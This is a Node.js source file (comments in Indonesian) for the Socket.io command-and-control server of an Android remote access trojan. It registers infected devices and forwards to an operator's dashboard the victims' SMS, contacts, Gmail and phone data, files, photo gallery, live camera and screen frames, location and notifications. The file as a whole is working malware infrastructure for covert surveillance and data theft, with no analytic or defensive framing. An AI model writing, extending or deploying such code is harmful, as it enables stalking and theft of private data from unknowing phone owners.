const { Server } = require('socket.io');
const { EventEmitter } = require('events');
const { DEVICES_FILE, RAT_SESSIONS_FILE } = require('../config/constants');
const { readJsonSafe, writeJsonSafe } = require('../utils/fileManager');
const logger = require('../utils/logger');

// ─── STATE ───────────────────────────────────────────────────────
let io = null;
let devices = {};
const cameraFrames = {};
const sessions = {}; // Shared dengan auth.controller.js
const ratEvents = new EventEmitter();
ratEvents.setMaxListeners(100);

// ─── PERSISTENCE ─────────────────────────────────────────────────
function loadDevices() {
  return readJsonSafe(DEVICES_FILE, {});
}

function saveDevices() {
  writeJsonSafe(DEVICES_FILE, devices);
}

// Load & save RAT sessions dari/ke disk
function loadSessions() {
  const saved = readJsonSafe(RAT_SESSIONS_FILE, {});
  Object.assign(sessions, saved);
  logger.info('RAT', `Loaded ${Object.keys(saved).length} RAT sessions from disk`);
}

function saveSessions() {
  writeJsonSafe(RAT_SESSIONS_FILE, sessions);
}

/**
 * Simpan session RAT ke memory + disk.
 * Dipanggil dari auth.controller.js saat /validate dan /myInfo.
 */
function saveRatSession(key, data) {
  sessions[key] = data;
  saveSessions();
}

/**
 * Hapus session RAT dari memory + disk.
 * Dipanggil dari auth.controller.js saat /logout.
 */
function deleteRatSession(key) {
  delete sessions[key];
  saveSessions();
}

// Load saved data saat startup
devices = loadDevices();
loadSessions();

// ─── BROADCAST HELPERS ───────────────────────────────────────────
function broadcastToControllers(event, data, uid) {
  if (!io) return;
  io.sockets.sockets.forEach((s) => {
    if (s.data.uid === uid) {
      s.emit(event, data);
    }
  });
}

function broadcastToUid(uid, event, data) {
  broadcastToControllers(event, data, uid);
}

function getDeviceListForUid(uid) {
  return Object.entries(devices)
    .filter(([id, d]) => d.uid === uid)
    .map(([id, d]) => ({
      id: d.id,
      name: d.name || d.model || 'Unknown',
      status: d.status || 'Offline',
      lastSeen: d.lastSeen || new Date().toISOString(),
      battery: d.battery || 0,
      model: d.model || 'Unknown',
      androidVersion: d.androidVersion || 'Unknown',
      release: d.androidVersion || 'Unknown'
    }));
}

// ─── SOCKET.IO INIT ──────────────────────────────────────────────
function initSocketIO(server) {
  io = new Server(server, {
    cors: { origin: '*' },
    maxHttpBufferSize: 10e6
  });

  io.on('connection', (socket) => {
    // Controller join (admin dashboard)
    socket.on('controller:join', (data) => {
      const token = data?.token;
      if (!token || !sessions[token]) {
        socket.emit('auth:error', { message: 'Unauthorized' });
        return socket.disconnect();
      }
      const username = sessions[token].username;
      const uid = sessions[token].uid;
      socket.data.uid = uid;

      // Kirim daftar device ke controller (dari RAM)
      const devList = getDeviceListForUid(uid);
      socket.emit('devices:update', devList);
    });

    // Device register (RAT client)
    socket.on('device:register', (data) => {
      const { deviceId, name, battery, uid, sdkVersion, androidVersion, charging } = data;

      const finalName = name || deviceId || 'Unknown Device';
      const finalModel = name || deviceId || 'Unknown Model';

      devices[deviceId] = {
        uid,
        id: deviceId,
        name: finalName,
        model: finalModel,
        socketId: socket.id,
        lastSeen: new Date().toISOString(),
        battery: battery || 0,
        status: 'Online',
        charging: charging || false,
        androidVersion: androidVersion || 'Unknown',
        sdkVersion: sdkVersion || 0,
        info: data
      };

      saveDevices();
      socket.join(`device:${deviceId}`);
      logger.info('RAT', `Device registered: ${finalName} (${deviceId})`);
      broadcastToUid(uid, 'devices:update', getDeviceListForUid(uid));
    });

    // Device status update
    socket.on('device:status', (data) => {
      if (!data || !data.deviceId) return;
      const dev = devices[data.deviceId];
      if (!dev) return;

      const status = data.status;
      // Payload device:status dari client bisa berupa objek (smsList,
      // notifList, installedApps, flashlight, dll). Jangan menimpa field
      // status Online/Offline dengan objek; simpan hanya field ringan.
      if (status && typeof status === 'object' && !Array.isArray(status)) {
        if (typeof status.battery === 'number') {
          dev.battery = Math.round(status.battery);
        } else if (typeof status.battery === 'string' && /^\d+$/.test(status.battery.trim())) {
          dev.battery = parseInt(status.battery.trim(), 10);
        }
        if (typeof status.charging === 'boolean') dev.charging = status.charging;
      } else if (typeof status === 'string' && status.trim()) {
        dev.status = status.trim();
      }
      if (dev.status !== 'Offline') dev.status = 'Online';
      dev.lastSeen = new Date().toISOString();

      // Teruskan payload status lengkap ke panel pemilik perangkat agar
      // daftar SMS/notifikasi/status real-time tampil.
      broadcastToUid(dev.uid, 'device:status', data);
      broadcastToUid(dev.uid, 'devices:update', getDeviceListForUid(dev.uid));
    });
    
     // Command Response  
    socket.on('command_response', (data) => {
    const dev = devices[data.deviceId];
    if (dev) broadcastToUid(dev.uid,   'command_response', data);
    });

    // Camera frame (live)
    socket.on('camera:frame', (data) => {
      const { deviceId, frame } = data;
      cameraFrames[deviceId] = frame;

      if (devices[deviceId]) {
        const uid = devices[deviceId].uid;
        io.sockets.sockets.forEach((s) => {
          if (s.data.uid === uid) {
            s.emit('camera:frame', { deviceId, frame });
          }
        });
      }
    });

    // Screen frame
    socket.on('screen:frame', (data) => {
      const { deviceId, frame } = data;
      if (devices[deviceId]) {
        broadcastToUid(devices[deviceId].uid, 'screen:frame', { deviceId, frame });
      }
    });

    // Notification from device
    socket.on('device:notif', (data) => {
      const dev = devices[data.deviceId];
      if (dev) broadcastToUid(dev.uid, 'device:notif', data);
    });

    // Location
    socket.on('device:location', (data) => {
      const dev = devices[data.deviceId];
      if (dev) {
        const uid = dev.uid;
        io.sockets.sockets.forEach((clientSocket) => {
          if (clientSocket.data && clientSocket.data.uid === uid) {
            clientSocket.emit('device:location', data);
          }
        });
      }
    });

    // Contacts
    socket.on('device:contacts', (data) => {
      const dev = devices[data.deviceId];
      if (dev) broadcastToUid(dev.uid, 'device:contacts', data);
    });

    // SMS
    socket.on('device:sms', (data) => {
      const dev = devices[data.deviceId];
      if (dev) broadcastToUid(dev.uid, 'device:sms', data);
    });

    // Apps
    socket.on('device:apps', (data) => {
      const dev = devices[data.deviceId];
      if (dev) broadcastToUid(dev.uid, 'device:apps', data);
    });

    // Gmail
    socket.on('device:gmail', (data) => {
      const dev = devices[data.deviceId];
      if (dev) {
        broadcastToUid(dev.uid, 'device:gmail', data);
      }
    });

    // Phone
    socket.on('device:phone', (data) => {
      const dev = devices[data.deviceId];
      if (dev) {
        broadcastToUid(dev.uid, 'device:phone', data);
      }
    });

    // Files
    socket.on('device:files', (data) => {
      const dev = devices[data.deviceId];
      if (dev) broadcastToUid(dev.uid, 'device:files', data);
    });

    // Gallery
    socket.on('device:gallery', (data) => {
      if (!data || !data.deviceId) return;
      const dev = devices[data.deviceId];
      if (dev) {
        broadcastToUid(dev.uid, 'device:gallery', data);
      }
      ratEvents.emit('device:gallery', data);
    });

    // File data (downloadFile response, tidak membawa deviceId)
    socket.on('device:filedata', (data) => {
      if (!data) return;
      const devEntry = Object.entries(devices).find(([id, d]) => d.socketId === socket.id);
      const deviceId = devEntry ? devEntry[0] : null;
      const normalized = deviceId ? { ...data, deviceId } : data;
      if (devEntry) {
        broadcastToUid(devEntry[1].uid, 'device:filedata', normalized);
      }
      ratEvents.emit('device:filedata', normalized);
    });

    // Disconnect
    socket.on('disconnect', () => {
      for (const id in devices) {
        if (devices[id].socketId === socket.id) {
          devices[id].status = 'Offline';
          devices[id].lastSeen = new Date().toISOString();
          saveDevices();
          broadcastToUid(devices[id].uid, 'devices:update', getDeviceListForUid(devices[id].uid));
          logger.info('RAT', `Device disconnected: ${devices[id].name} (${id})`);
          break;
        }
      }
    });
  });

  logger.info('SERVER', 'Socket.io RAT server initialized');
  return io;
}

function getIO() {
  return io;
}

module.exports = {
  initSocketIO,
  getIO,
  devices,
  cameraFrames,
  sessions,
  ratEvents,
  saveRatSession,
  deleteRatSession,
  getDeviceListForUid,
  broadcastToUid
};
